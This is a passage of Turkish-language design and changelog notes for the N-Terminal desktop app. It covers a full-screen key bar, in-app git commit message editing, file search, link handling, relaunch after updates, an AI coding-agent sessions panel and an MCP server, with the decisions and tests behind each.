nano `Ctrl+O ⏎` / `Ctrl+X`, less/man/htop `q`, fzf `Esc`). Bilinmeyen programda
düğme yok (yanlış programa `:q!` başka bir şey yapar), Durdur var; bilinen
programda Durdur yok — vim kesmeyi yok sayıyor, git'in açtığı vim'de kesme
git'i öldürüp vim'i sahipsiz bırakırdı.

Yan kararlar:

- **Tuşlar xterm'e gidiyor, çubuğa değil.** Kodlama (F tuşları,
  değiştiriciler, uygulama imleç kipi, IME, köşeli yapıştırma) xterm'in;
  kutuda yeniden yazmak her biri için ayrı bir hata demekti. Çubuk YAZILAN
  YERİ ve çıkış yolunu taşıyor, düğmeler `mousedown`ı engelliyor (odak xterm'de
  kalıyor, vim'e odak kaybı bildirimi gitmiyor). Noktanın yanıp sönmesi odağın
  programda olduğunu söylüyor; premium'da kutunun odak halkası.
- **Program adı ön plandaki gruptan** (`pty_foreground`): mac/Linux'ta master
  ucundan `tcgetpgrp` (BSD master için denetleyen terminal şartı aramıyor;
  ölçüldü), grubun EN GENÇ süreci — `git pull` zincirinde vim. macOS
  `proc_listpgrppids` pid SAYISI döndürüyor (bayt değil; ölçüldü), başlangıç
  zamanı `proc_pidinfo(PROC_PIDTBSDINFO)`ten; Linux `/proc/*/stat`. Windows'ta
  grup yok: kabuğun süreç ağacının en derin torunu
  ([`winproc.rs`](src-tauri/src/winproc.rs), Toolhelp32). Dosya std ve `procs::Proc`
  dışında bir şeye dayanmıyor, çünkü uygulamanın tamamı mac'te Windows hedefine derlenemiyor
  (Tauri'nin kaynak derleyicisi `llvm-rc` yok); tek başına `rustc --target
  x86_64-pc-windows-msvc --emit=metadata` ile denetlendi. Arayüz tam ekrana
  girince soruyor, ekrandayken saniyede bir tazeliyor (less'te `v` vim açıyor).
  Ad okunamazsa çalışan komutun son halkasından (`commandProgram`); o zaman
  düğme yalnızca komut programı doğrudan çalıştırıyorsa (`vim x`), `git` gibi
  bir başlatıcıda değil.
- **Ad bir sürüm numarasıysa yazılan ad gösteriliyor** (`procs::shown_name`).
  macOS süreç adı olarak çalışan DOSYANINKİNİ veriyor. Claude Code sürüm adlı bir
  dosyaya bağ olarak kuruluyor (`~/.local/bin/claude` → `…/versions/2.1.291`) ve
  çubukta "claude" yerine "2.1.291" yazıyordu (bildirilen, 2026-12-23). Linux
  çağrılan adı veriyor; Windows'ta denenmedi.
- **Tam ekranda düz Ctrl+harf programın** (`programOwnsKey`, Windows/Linux).
  Uygulamanın kısayolları yakalama aşamasında xterm'den önce çalışıyordu:
  vim açıkken Ctrl+W sekmeyi kapatıyor, Ctrl+R geçmiş aramasını açıyordu.
  Ctrl+Shift, Ctrl+Tab ve Ctrl+rakam uygulamada kaldı.
- **Durdurma silahı çubukta** (`armStop`): tam ekranda çubuk görünüyorsa balon
  yok. Komut satırı kapalıyken (klasik terminal) çubuk da yok, balon kalıyor.

**Doğrulama.** `inputMode.test.ts` (kip, `programOwnsKey`), `keyPrograms.test.ts`
(eylem tablosu, ad sadeleştirme, `constructor` adlı süreç), `labels.test.ts`
(`commandProgram`), `CommandInput.test.tsx` › "tam ekran programın tuş çubuğu",
`stopRunning.test.ts`, Rust: `pty_tests.rs` › `on_plandaki_program_ve_kip_okunuyor`
(etkileşimli bash, HOME/HISTFILE geçici: istemde program yok, `sleep 30` →
"sleep", kanonik + yankı), `surum_adli_programin_yazilan_adi_gorunuyor` (yalnızca
macOS; test ikilisinin `2.1.291` adlı kopyası `claude` bağıyla çalışıyor),
`proc_stat_satiri_ayrisiyor`, `winproc_tests.rs`.

### 1.35 Git mesajları kutuda: vim hiç açılmıyor

Aynı bildirimin (1.34) ikinci yarısı: tuş çubuğu vim'den çıkışı kolaylaştırdı
ama `git pull` hâlâ vim açıyordu. Artık açmıyor.

**Akış.** Entegrasyon betikleri (zsh, bash, pwsh, cmd) `GIT_EDITOR`'ü yardımcı
betiğe yönlendiriyor ([`nterminal-edit.sh`](src-tauri/shell-integration/nterminal-edit.sh)):
yalnızca ayar açıksa (`NTERMINAL_GIT_EDITOR`, spawn env'i) ve kullanıcı
`GIT_EDITOR`'ü kendisi ayarlamadıysa; üst NTerminal sekmesinden miras kalan
değer siliniyor. Betik önce kullanıcının açık tercihine bakıyor (`git config
core.editor`, `VISUAL`, `EDITOR` — `GIT_EDITOR`'ü biz kurduğumuz için git'in
sırasının kalanı orada); yoksa `633;P;EditFile=<mutlak yol>` gönderip yankıyı
kapatıyor ve iki satır bekliyor: 2 sn içinde `ack` (gelmezse uygulama
özelliği bilmiyor → `vi`), sonra sonuç (`ok` → 0, `cancel` → 1, `editor` →
`vi`). Oturum (`requestEdit`) onayı hemen yazıyor, kutu açılamıyorsa
`editor`; komut biterse istek düşüyor. Kutu `GitMessageEditor`a dönüyor:
düzenlenecek satırlar üstte, git'in `#` açıklamaları altta soluk, makas
çizgisinden sonrası (`commit -v` farkı) olduğu gibi geri yazılıyor
([`gitMessage.ts`](src/lib/gitMessage.ts)). Yazma `writeTextFile`ın
beklenen-içerik denetimiyle.

Yan kararlar:

- **Yanıt satır sonu `\n`, `\r` değil.** Betik kanonik kipte okuyor; `\r`nin
  satıra dönmesi ICRNL'e bağlı.
- **`bash '<yol>'` ile çağrı.** Betikler çalıştırılabilir yazılmıyor ve macOS
  yolunda boşluk var (Application Support); git düzenleyiciyi kabukla
  çalıştırıyor. Git for Windows kendi bash'iyle çalıştırdığı için iki
  platformda aynı dosya; yol `cygpath -w` ile Windows biçimine çevriliyor.
- **Mutlak yol.** git çalışma ağacının kökünden `.git/COMMIT_EDITMSG`
  verebiliyor; uygulama dosyayı kendi sürecinden okuyor.
- **Ayar kapatılınca açık sekmeler de eski yola dönüyor:** betik her seferinde
  soruyor, yanıt `editor`. Açmak yeni sekmelerde geçerli (betik kabuk açılırken
  kuruluyor).

**Doğrulama.** `tests/shell_integration.rs` › `git_duzenleyicisi_*` (gerçek
`git merge`, gerçek PTY, kullanıcı ayarları yalıtılmış: onay → commit, iptal →
commit yok, onay gelmezse yedek düzenleyici, kullanıcının `EDITOR`'ü →
uygulamaya hiç sorulmuyor), `TerminalSession.test.ts` › "git mesaj isteği",
`gitMessageEditor.test.tsx`, `gitMessage.test.ts`, `shellint_tests.rs`.
**Denenmedi:** Windows (Git for Windows'un bash'i ConPTY altında `/dev/tty` ve
`stty`; PowerShell ve cmd yolları). Bu makinede derlenemiyor.

### 1.36 Açık dosyada arama

BİLDİRİLEN: "bir dosya açıkken arama için Cmd+F yapınca gidip terminalden
search ediyor, dosyadan değil." Görüntüleyicinin araması yoktu; kısayol
(`findInTerminal`) paneli kapatıp terminalde arıyordu (o da bilinçliydi:
terminalin çubuğu panelin altında kalırdı).

**Akış.** Görüntüleyici (`FileViewer`) açıkken kendi aramasını kaydediyor
([`provideViewerFind`](src/lib/fileFind.ts)); genel dinleyici (`App.tsx`) kayıt
varsa onu açıyor, yoksa (görsel açık) eski yol. Yazı alanında genel dinleyici
kısayolu bırakıyor (metin kutusu); orada görüntüleyicinin kendi `onKeyDown`'u
karşılıyor — Windows'ta `Ctrl+F` de (`isFindKey`). Çubuk [`FileFind`](src/components/FileFind.tsx):
Enter / Shift+Enter / F3 / ⌘G, Esc kapatıyor (`data-owns-escape`, panel
kapanmıyor), odak geldiği yere dönüyor. Etkin eşleşme bir KONUMDAN bulunuyor
(`anchor` → `matchAtOrAfter`): sorgu ya da metin değişince eşleşmeler yeniden
hesaplanıyor, işaretli olan yerinde kalıyor. Ekran yalnızca ARAMA değişince
kaydırılıyor (`revealKey`; düzenlerken yazılan harf değil). Okurken işaretler
satırların içinde (`foundLine`), düzenlerken yazı alanının altında yalnızca
eşleşmeli satırları çizen bir katmanda (`FindLayer`, `top: calc(var(--row) *
1lh)`); etkin eşleşme yazı alanında seçiliyor.

Yan kararlar:

- **Şerit, yüzen kutu değil.** İlk hâli terminaldeki gibi kodun sağ üstünde
  yüzüyordu. Ağacın yanındaki dar görüntüleyicide kutu ilk üç satırı bütünüyle
  örttü; dosyanın başındaki bir eşleşme kutunun altında kaldı ve yukarı
  kaydırılamadı (düzenekte görüldü). Şerit başlığın altında, IntelliJ'deki gibi.
- **Kurallar içerik aramasıyla (Rust `search::matcher`) aynı.** Seçenekler
  (`ui.searchFlags`) ortak; aynı sorgu iki yerde farklı eşleşmemeli. Beklenen
  değerler Rust'ın kendisiyle üretildi (regex 1.13.1). Farklar kapatıldı:
  JavaScript'in `\w`/`\d`'si ASCII → `\p{…}` sınıfları; `\-`, `\#` gibi
  gereksiz kaçışlar `u` kipinde hata → `\xHH`; tam sözcük Unicode'a göre.
- **Geri bakış YOK.** Unicode sözcük sınırı ifadenin içinde geri bakış isterdi;
  `webkitDenetimi.test.ts` arayüz kodunda geri bakışı yasaklıyor. Sınır
  eşleşmeden sonra iki yanındaki harfe bakılarak sınanıyor (`wholeWordCheck`).
  Bedeli: düzenli ifade + tam sözcükte `a|ab` aynı yerde önce `a`yı bulup
  sınava takılınca `ab` denenmiyor (Rust bulurdu); kullanıcının yazdığı
  `\b`/`\B` JavaScript'in (ASCII).
- **Sınır 9.999 eşleşme** ("9999+"): yarım megabaytta tek harf yüz binlerce
  `<mark>` olurdu.

**Doğrulama.** `fileFind.test.ts` (kurallar, Rust'la aynı çıktılar),
`fileFind.test.tsx` (açma, gezinme, Esc, seçimden doldurma, düzenleme, dosya
paneli), `titlebar.test.tsx`. Düzenekte Chromium ve ekran dışı WebKit: işaretler
düzenlerken renkli katmanla hizalı (Chromium 0 px, WebKit en çok 1 px).
**Denenmedi:** gerçek pencerede (Tauri) ve Windows'ta.

### 1.37 Programın yazdığı bağlantılar tarayıcıyı açmıyordu

**Bildirilen:** bir bağlantıya tıklayınca "Do you want to navigate to
http://localhost:18432/? WARNING: This link could potentially be dangerous"
penceresi çıkıyor, OK'den sonra tarayıcı açılmıyor.

**Kök neden.** Pencere uygulamanın değil, xterm'in. Düz metin URL'ler
`WebLinksAddon`dan geçiyor ve uygulama onlara kendi işleyicisini veriyordu
(`api.openExternal`). Programın OSC 8 ile yazdığı bağlantıları (ekranda bir
metin, arkasında bir adres) ise xterm'in KENDİ sağlayıcısı yakalıyor ve önce o
davranıyor; `linkHandler` seçeneği verilmeyince varsayılanı `confirm()` +
`window.open()`. Webview'de `window.open` hiçbir şey açmıyor. Bildirilen
bağlantının metni adresin kendisiydi; iki tür ekranda ayırt edilemiyordu.

**Çözüm.** `linkHandler` (TerminalSession) ve iki yolun buluştuğu tek yöntem,
`openLink`: ikisi ayrı yazıldığında biri unutulmuştu. İki karar:

- **`allowNonHttpProtocols` kapalı.** xterm o zaman yalnızca `http`/`https`
  bağlantılarını tıklanabilir yapıyor; program çıktısındaki `file:` ya da özel
  bir şemayı tek tıkla açmak çıktıyı yazan herkese kod çalıştırma yolu verirdi.
- **Onay penceresinin yerine ipucu.** Kaldırılan `confirm` bir işe yarıyordu:
  OSC 8 bağlantısının metni adresinden farklı olabilir. Gerçek adres fare
  üstündeyken `title` ipucu olarak görünüyor (VS Code, Windows Terminal da
  böyle).

**Doğrulama.** `TerminalSession.test.ts` › "programın yazdığı bağlantı (OSC
8)": bağlantıyı xterm'in GERÇEK sağlayıcısından tıklıyor (iç API,
`_core._linkProviderService`; jsdom'da fare tıklaması kurulamıyor). Düzeltme
geri alınınca dört testin üçü düşüyor (onay penceresi, ipucu, hata bildirimi);
dördüncüsü `http` dışı şemaların tıklanamazlığını bağlıyor.
**Denenmedi:** gerçek pencerede (Tauri).

### 1.38 Güncellemeden sonra Dock'ta ikinci simge

**Bildirilen** (0.4.16, macOS): "güncelle ve yeniden başlat dediğimde eskisini
tekrardan açmıyor, yeni bir terminal açıp sağ tarafa atıyor." Dock'ta sabit
duran simge sönük kalıyor, uygulama sağda ikinci bir simgeyle çalışıyor.

**Kök neden.** Tauri'nin yeniden başlatması (`tauri::process::restart`) yeni
süreci `open -n` ile, eskisi daha KAPANMADAN açıyor. Sabit simge o an eski
sürece bağlı; ikinci sürece yeni bir simge açılıyor, eski kapanınca sabit olan
sönüyor. Zamanlamaya bağlı: geliştirme Mac'inde 0.4.13 → 0.4.14 güncellemesi
sabit simgeye oturmuş.

**Ölçüm** (macOS 27, Dock'un erişilebilirlik ağacı 15 ms'de bir okunarak; sabit
simge için Dock'ta duran bir sistem uygulaması):

| Açılış | İkinci simge |
| --- | --- |
| eski süreç yaşarken `open -n` (Tauri) | 6/6 |
| kapandığı anda `open -n` | 4/4 |
| 0,1 / 0,3 / 0,8 sn sonra `open -n` | 0/12 |
| kapandığı anda bayraksız `open` | 0/4, ama iki çağrı -600 ile düştü |
| 0,1 / 0,3 sn sonra bayraksız `open` | 0/8 |

**Çözüm** (`update::relaunch_after_exit`). Uygulama kapanmadan önce küçük bir
kabuk betiği başlatıyor, sonra `app.exit(0)`. Betik eski sürecin kapanmasını
bekliyor, 0,3 sn pay bırakıyor, bayraksız `open` çağırıyor, düşerse yineliyor.
`-n` yalnızca aynı paketten başka bir süreç zaten çalışıyorsa: bayraksız `open`
onu öne getirip bizimkini açmazdı. Yardımcı başlatılamazsa Tauri'nin yolu.

**Yeniden açan ESKİ sürümün kodu.** Düzeltme, bu sürümden SONRAKİ güncellemede
işe yarıyor; 0.4.16 ve öncesinden geçerken ikinci simge son bir kez çıkabilir.
Uygulamadan çıkıp sabit simgeden açmak yetiyor.

**Doğrulama.** `update_tests::yeniden_acilis` betiğin kendisini koşuyor
(yalnızca `open` sahte). Uçtan uca, §1.11'deki yöntemle: düzeltmesiz kopyada iki
simge, düzeltmelide dört güncellemenin dördünde tek simge ve geri gelen sekmeler.
Betik sabit simgeyle boşta 6/6, yük altında 5/5 aynı simgeden açtı.
**Denenmedi:** bildirilen Mac'te.

### 1.39 Grup bölmesinin genişliği

**İSTEK:** "grup sekmesini uzatabilmeliyim, sağa sola kaydırmak istiyorum" ve
"grup altındaki sekmelerin üzerine gelince cursor pointer olsa daha iyi olur."
Geniş bölme 248 px'e sabitti, uzun grup ve sekme adları kırpılıyordu.

Sağ kenar sürükleniyor (`railWidth`, 200–480 px; dar pencerede en çok `40vw`).
Düzenek öteki sütunlarınkiyle aynı: sürerken DOM'a, bırakınca ayara. Ayara
ÇİZİLEN genişlik gidiyor (`FilePanel`deki gibi), sürükleme de çizilen kenardan
başlıyor; tutamağa yalnızca tıklamak bir şey yazmıyor, yoksa dar pencerede bir
tık seçilmiş genişliği silerdi. Dar bölmede tutamak yok: genişliği karo kadar.

**Doğrulama.** `railTree.test.tsx` › "geniş rayın genişliği". Düzenekte
(Chromium) gerçek fareyle: 1280 ve 760 px pencerede sürükleme, iki sınır, tık.
**Denenmedi:** gerçek pencerede (Tauri) ve Windows'ta.

### 1.40 Sekmelerin altında "Sessions"

**İSTEK:** "Sekmeler altına (en alta) sessions diye bir bölüm ekleyelim …
sıralama her zaman en son session en üstte olmalı, yerleri değişmemeli … üstte
son çalıştırılan 5 session … grup oluşturup sessionları gruplarda
toplayabilmeliyim … isimlerini de değiştirebilmeliyim … bir sekmede claude
açarsam o zaman bunlar gözükmeli, gemini kullanırsam gemini, codex ise codex …
sessionlar karışmamalı." Sonradan: "Session'ı uygulamada açmak için ufak bir icon
koy ve sağ tıklayınca da seçenek gelsin." 0.4.18'den sonra: "bu sessions listesini
küçültebilmeliyim, aynı sekmeleri sağa sola sürüklediğimiz gibi. Sessionlar kapalı
gelsin, kişi isterse açsın … kopyalamaya basınca `/resume <kimlik>` bu şekilde
kopyalasın, ben ona göre tek terminalde ilerlemek istiyorum … son 1 aylık
session'larımı getiriyor sadece."

**Kaynak araçların kendi kayıtları** (`agents.rs`), yalnızca okunuyor. Adlar,
session grupları ve bağlar N-Terminal'in dosyasında (`agent-sessions.json`,
belge `agentMeta.ts`in). Başlık iki dilde de "Sessions": arayüzde "oturum"
terminalin oturumu.

| Araç | Kayıt | Açık oturum nereden |
| --- | --- | --- |
| Claude Code | `~/.claude/projects/<klasör>/<uuid>.jsonl` | `~/.claude/sessions/<pid>.json` |
| Codex | `~/.codex/sessions/YYYY/MM/DD/rollout-*.jsonl` | klasör + zaman |
| Gemini CLI | `~/.gemini/tmp/<proje>/chats/session-*` | klasör + zaman |
| Grok Build | `~/.grok/sessions/<klasör>/<kimlik>/summary.json` | `~/.grok/active_sessions.json` |
| Qwen Code | `~/.qwen/projects/<klasör>/chats/<kimlik>.jsonl` | klasör + zaman |

**Kararlar.**

- **Hangi proje.** Git deposunun kökü; worktree ana depoya sayılıyor, ana klasör
  proje değil (`agents::locate`). Bir sekmede çalıştırılmış oturum o sekmenin
  grubuna BAĞLI, ötekiler klasöre en yakın gruba (`sessionOwners`).
- **Ana klasör elle seçilebiliyor** (`AgentMeta.folders`). Bildirilen (0.4.19,
  Windows): sekmeler `Portal/Web` ve `Portal/Api` depolarında, Claude depo olmayan
  `Portal`da; 266 oturumun hiçbiri görünmüyordu. Üst klasör kendiliğinden
  sayılmıyor (`~/Work` bütün projeleri getirirdi), seçim kullanıcının. Kural en
  sonda: geniş bir seçim başka grubun projesini almıyor. `defaultCwd` değil, çünkü
  o yeni sekmenin klasörü.
- **"Tüm sessionlar"ın sağı** (`SessionDetail.tsx`, `ui.page === "session"`).
  İSTEK: "sağ tarafta en son açık terminal kalıyor, kafa karıştırıyor". Portlar
  gibi terminalin üstünde bir katman: ölçüsü değişmiyor. Bir sekme etkinleşince
  katman kapanıyor, liste kalıyor; satıra basmak geri getiriyor. Son mesajlar
  kaydın yalnızca sonundan okunuyor (`agents::messages`, en çok 16 MB): kayıtlar
  yüzlerce MB olabiliyor (ölçülen en büyüğü 320 MB). Grok'un konuşma biçimi
  bilinmiyor, orada "okunamıyor" yazıyor.
- **"Tüm sessionlar" paneli** (`SessionBoard.tsx`, kurallar `lib/sessionBoard.ts`).
  İSTEK: "claude-session-board uygulamamız var, içeriğini NTerminal'e taşımamız
  gerekiyor … genel sessionlara bakabildiğimiz bir buton … komut geçmişi butonu
  üzerine … sekmeler kısmı yerinde açılması doğru olur … tek tık yalnızca seçsin …
  klasörleri daralt aç tekilleşsin, toggle olsun". Sağ panelde bir sekme olarak
  önerildi, istenmedi.
  - Adlar ve session grupları alttaki bölümle ORTAK. Projesi hiçbir N-Terminal
    grubunda olmayan klasörün grupları `folder:<yol>` anahtarında.
  - Masaüstü oturumları burada görünür (`board.hideApp`, `showApp`tan ayrı):
    ölçülen 545 oturumun neredeyse hepsi masaüstü uygulamasından.
  - Çalışıyor / bekliyor Claude'un süreç kaydındaki `status`tan
    (`agents::Activity`). Öteki araçlar bildirmiyor, nokta çıkmıyor. Panel
    açıkken liste 20 sn'de bir tazeleniyor.
  - Aynı adlı klasörlerin yanında yolu yazıyor (proje D:'den C:'ye taşınmıştı);
    `.claude/worktrees/<ad>` projesine sayılıyor.
  - **İçe aktarma** (`lib/boardImport.ts`, `agents::read_session_board`).
    SessionBoard oturumu Claude uygulamasının `local_*` kimliğiyle kaydediyor;
    karşılığı uygulamanın aynı adlı kayıt dosyasındaki `cliSessionId`. Claude Ekim
    2026'da bu kayıtları `%LOCALAPPDATA%\Claude-Data`ya taşıdı; eski yere bakan
    `claude_app_id` de o zamandan beri boş dönüyordu ("uygulamada aç" kopya
    ekleyebiliyordu), birlikte düzeldi.
  - SessionBoard'dan alınmayanlar: klasör birleştirme, kopya session, arşiv.
- **Ana grup ve sürükle-bırak** (0.4.23; `useBoardDrag.ts`, `useBoardPick.ts`).
  İSTEK: "Sürükle bırak yapabilmeliyiz … ana grup oluşturup, bir kaç grubu altına
  taşıyabilmeliyim. Örnek olarak scratch diye bir kaç grup var". Kararlar:
  - Ana grup KLASÖR toplar ve tek düzeydir. Üyelik `BoardFolder.main`da, sıra
    `boardOrder`da (klasörler ve ana gruplar tek listede); boşken ada göre. Başlığa
    bırakmak yer seçmek değil: ada göre dizili panel öyle kalıyor.
  - Session'ın sırası elle verilmiyor (en son çalıştırılan üstte); önerildi, kabul
    edildi.
  - Session yalnızca kendi klasöründe taşınıyor. Başka klasörün grubuna konunca grup
    iki klasörde birden çıkıyordu (denendi).
  - `dragstart`ta DOM değişmiyor, işaretler sözde öğe: WebKit yerleşim kayınca
    sürüklemeyi iptal ediyor. "3 session seçili" yazısı o yüzden seçim yapılınca,
    ekranın dışında çiziliyor.
  - Sürerken liste bekletiliyor (20 sn'lik tazeleme tutulan satırı kaldırabilir) ve
    `dragend` öğenin kendisinden dinleniyor: satır DOM'dan kalkınca olay belgeye
    çıkmıyor (WebView2'de ölçüldü).
  - Alt menü pencerenin altından taşıyordu, kırpma artık `MenuPanel`de; listenin son
    satırlarında "Yeni ana grup…"a ulaşılamıyordu.
  - 0.4.22 ve öncesi bu alanları tanımıyor: eski sürüm dosyayı yazarsa ana gruplar ve
    sıra düşer.
  - Windows'ta gerçek fareyle denendi (ayrı veri klasörü, 24 klasör, 548 session).
    **Denenmedi:** macOS.
- **Daraltma, renk ve silme** (0.4.25). İSTEK: "sessions kısmında son
  çalıştırılan ve gruplanmamış sekmeleri aç kapa yapabilmeliyim … tüm sessionları
  göster iconu aslında sessions yazan yerin yanında olması gerekiyor … grupları
  renklendirmeler … sessionları silebilmeliyim … Son oturumlar için göster gizle".
  - Daraltma grup başına (`recentClosed`, `looseClosed`), gizleme bölümde ve panelde
    ayrı (`showRecent`, `board.showRecent`).
  - Renk başlığın `--ink`inde; temaya göre okunur hâle getiriliyor (`readableAccent`).
  - Silmek kaydı çöp kutusuna taşıyor (`agents::delete`, `platform::move_to_trash`):
    konuşmanın başka kopyası yok. Arayüz yol değil araç ve kimlik gönderiyor, dosyayı
    listeyi kuran okuyucular buluyor. Açık session iki yerde de eleniyor.
  - Windows'un çöpü, içinde 260 karakterden uzun yol olan KLASÖRÜ almıyor ve kalıcı
    silmeyi soruyor (ölçüldü; kısa 8.3 yoluyla verilince de çöpe girmeden siliniyor, 270
    karakterlik tek dosya ise giriyor). Konuşmanın yanındaki klasör sığmıyorsa yerinde
    kalıyor (`fits_trash`), soru çıkmıyor.
  - Hepsi tek `SHFileOperationW` çağrısında (ayrı ayrı çağrı 90–170 ms tutuyor). Kilitli
    dosyada çağrı orada DURUYOR (0x20), kalanlar tek tek deneniyor. Neyin silindiğini
    dönen kod değil disk söylüyor: hata verse de bir kısmı gitmiş oluyor.
- **Alt gruplar** (0.4.25). İSTEK: "session gruplarının altına alt grup …
  ana grup kapanınca alt grupları ve sessionları da gizlensin". Kullanıcı bunu grup
  adının başına boşluk koyarak taklit ediyordu; ana grup kapanınca onlar kapanmıyordu.
  - Üst grup `SessionGroup.parent`ta, gruplar yine düz listede. Okuyan her yer
    `groupTree`den geçiyor: üstü bulunamayan ve (elle düzenlenmiş dosyada) birbirinin
    altında duran gruplar en üst düzeyde, kaybolmuyor. Alan yoksa grup eskisi gibi.
  - Düzey sınırı yok. İki düzeyle sınırlamak ayrı bir yasak isterdi ("alt grubu olan
    grup taşınamaz"); böyle tek kural var, grup kendi altına giremiyor.
  - Silmek içindekileri BİR üst düzeye bırakıyor: alt grubun sessionları ana gruba, ana
    grubun alt grupları en üst düzeye. Soru nereye gideceklerini yazıyor.
  - Session grubu üstüne sürüklenen grup eskiden yarısına göre önüne ya da arkasına
    giderdi; şimdi 8 px'lik kenarlar yanına, ortası altına (`groupDropAt`).
  - Bölümde görünen gruplar `sectionGroups`tan. **Bulunan hata:** "Ana klasör" sonradan
    seçilince o klasörde önceden açılmış gruplar bölümde görünmüyordu. Liste, grup
    açılırken projenin sahibi olanın anahtarında; sahibi yokken `folder:<yol>`da
    kalıyor, sahiplik değişince sessionlar geçiyor, grupları geçmiyordu. Kayıtlar
    taşınmıyor, okurken bulunuyor: seçim geri alınınca da doğru.
  - 0.4.23 ve öncesi `parent`ı tanımıyor: eski sürüm dosyayı yazarsa alt gruplar düz
    gruba döner, sessionları yerinde kalır.
  - Windows'ta gerçek fareyle ve gerçek dosyalarla denendi (ayrı veri klasörü; üç
    tasarım, koyu ve açık tema). **Denenmedi:** macOS.
- **Hangi araç.** Önce komut metni, anında; takma ad, betik ve entegrasyonsuz
  sekme için ön plandaki süreçler (`agent_running`). Yoklama yalnızca bir araç ya
  da tanınmayan yeni bir komut çalışırken; boşta zamanlayıcı yok.
- **Hangi oturum.** Claude ve Grok süreç numarasıyla yazıyor, kesin. Ötekilerde
  araç açıldıktan sonra o klasörde doğan kayıt (`matchRuns`); kuşkuda sekme
  işaretsiz kalıyor, yanlış oturum gösterilmiyor.
- **Sıra** açılış zamanından. Dosyanın değişme zamanı olsaydı her mesaj satırı
  oynatırdı.
- **Kimlik kabuğa yazılan komuta giriyor** (`claude --resume <id>`) ve dosyadan
  geliyor: harf, rakam ve `._-` dışı iki yerde de eleniyor (`valid_id`,
  `isSafeAgentId`).
- **Masaüstü ve IDE oturumları gizli**, sayısı yazıyor. Geliştirme Mac'inde 681
  Claude kaydının tamamı masaüstü uygulamasındandı.
- **Uygulamada aç** bir bağlantı (`agents::app_link`):
  `claude://resume?session=<kimlik>`, `codex://threads/<kimlik>`. Ötekilerin oturum
  açan uygulaması yok. Uygulamanın kurulu olduğu işletim sistemine soruluyor
  (`platform::opens_links`): `open_url` uygulama yoksa bunu bildirmiyor.
- **Claude uygulaması eski kimliği tanımıyor.** Bir oturumu sürdürürken ona yeni
  kimlik verebiliyor; eskisiyle açılırsa listesine ikinci bir kopya ekliyor (680
  oturumun 21'i, bu projede 41'in 5'i). Güncel kimlik uygulamanın kaydından
  bulunuyor (`claude_app_id`). Aynı kayıtta `/clear`den önceki BAŞKA konuşmalar da
  var; aynı konuşma ilk mesajının `uuid`inden tanınıyor.
- **Kapalı başlıyor**, tercih `open` alanında. 0.4.18'in `collapsed` alanı bilerek
  okunmuyor: oradaki `false`u kişi değil uygulama yazdı.
- **Yükseklik.** `null` = sekmelerden kalan yer; sürüklenince çizilen yükseklik
  yazılıyor. Alt sınır 120 px iki yerde: `MIN_HEIGHT` ve CSS (test bağlıyor).
- **Kopyalanan metin** çalışan aracın içine: `/resume <kimlik>` (`copyCommands`).
  Claude Code, Codex ve Qwen kimliği alıyor. Gemini (0.74.1) ile Grok yok sayıp
  seçim ekranını açıyor, onlarda kabuk komutu.
- **Kopyaladıktan sonra odak terminalde** (`focusWorkArea`). WebKit düğmeye
  basınca odağı satıra veriyor; ⌘V odaktan bağımsız terminale gittiği için sıradaki
  Enter satıra düşüp oturumu yeni sekmede açardı. Menü de kapanırken odağı satıra
  geri veriyor, o yüzden taşıma ertelenmiş (`setTimeout`).
- **"Son 1 ay" bizim sınırımız değil.** Taramada tarih süzgeci yok; geliştirme
  Mac'inde 682 kaydın 519'u 30 günden eski. Claude Code terminalde açılan oturumu
  30 gün kullanılmayınca siliyor (`cleanupPeriodDays`), Gemini de
  (`general.sessionRetention.maxAge`). Araçların ayarına dokunmuyoruz.
- **Dosyanın tamamı okunmuyor:** klasör ve ilk istem başta, başlık ve son zaman
  sonda. 681 kaydın iki ucu 0,3 sn; sonraki taramada yalnızca değişen dosya.

**Yolda çıkan iki tuzak.** `claude "mcp nedir"` tırnaklar atılınca `mcp` alt komutu
sanılıyordu. Çift tıkın ilki sekme açıp bölümü aşağı itiyor, ikincisi alttan gelen
başka bir oturumu açıyordu (`detail < 2`).

**Ağaç görünümünde yer paylaşımı.** `global.css`teki `.grail-groups:has(+ .agents)`
kuralı Kokpit'in kendi `.grail-groups { flex: 1 }` kuralına yeniliyordu: üç sekmelik
ağaç yerin yarısını tutuyordu (331 px, içeriği 246). Kurallar `kokpit.css`te.

**Doğrulama.** `agents_tests.rs`, `procs_tests.rs`, `agents.test.ts`,
`agentMeta.test.ts`, `agentSessions.test.ts`, `useAgents.test.ts`,
`agentSessions.test.tsx`. Uçtan uca, macOS'ta gerçek pencerede: ayrı veri ve ana
klasörle, aynı biçimde kayıt yazan sahte `claude`, `codex` ve `gemini` (takma ad,
`/clear`, sürdürme, iki proje, dışarıda açık oturum, yeniden açılış).
Sürükle-bırak ekran dışı WKWebView'de; boyutlandırma ve kopyalama da orada, gerçek
fare olaylarıyla. Uygulamada aç: Claude 19.56994'ün bağlantıya
ne yaptığı paketinden okundu, kimlik çevirisi gerçek kayıtlarda sayıldı.
**Denenmedi:** gerçek Codex, Gemini, Grok ve Qwen kurulumu (biçimler kaynak
kodlarından); Codex uygulamasını açmak; Windows ve Linux'ta uygulama.

### 1.41 MCP sunucusu

**İSTEK:** "Bir de MCP yapısı kuralım, N-Terminal'de her şey kontrol edilebilir
hale gelsin. Ayarlara MCP yapılandırmasını da ekle."

Kullanımı ve izinler `docs/ozellikler.md`de. Kod: `mcp.rs` (kapı), `mcp_tools.json`
(araç listesi), `store/mcpTools.ts` (araçların kendisi), `McpPanel.tsx`.

- **Uygulamanın içinde HTTP, ayrı bir stdio programı değil.** Sekmeler arayüzün
  deposunda yaşıyor; stdio programı yine çalışan uygulamaya bağlanmak zorundaydı.
- **HTTP elle yazıldı.** Tek adres ve istek başına bir bağlantı var; sunucu
  kütüphanesi yeni bağımlılık olurdu. İki protokol dönemi destekleniyor: 2026-07-28
  (`_meta`, `server/discover`) ve `initialize`li eskiler.
- **Kapı Rust'ta, iş arayüzde.** Token, izin ve argüman denetiminden geçmeyen çağrı
  webview'e hiç ulaşmıyor. Sunucu, arayüz dinleyicisini kurunca başlıyor
  (`mcp_ready`): Tauri olayları tamponsuz, erken çağrı kaybolurdu.
- **İzinler `settings.json`da değil.** O dosya dışa aktarılıyor ve MCP'nin ayar
  aracından değişiyor; MCP kendi iznini açabilirdi.
- **MCP'nin onayı kullanıcının onayından farklı** (`ConfirmRequest.guarded`): odak
  Vazgeç'te, Enter onaylamıyor. Pencere kullanıcı terminale yazarken açılabiliyor ve
  olağan onayda o Enter silmeyi onaylardı. Açık bir onay varken yenisi sorulmuyor,
  çünkü `askConfirm` öncekini iptal ediyor.
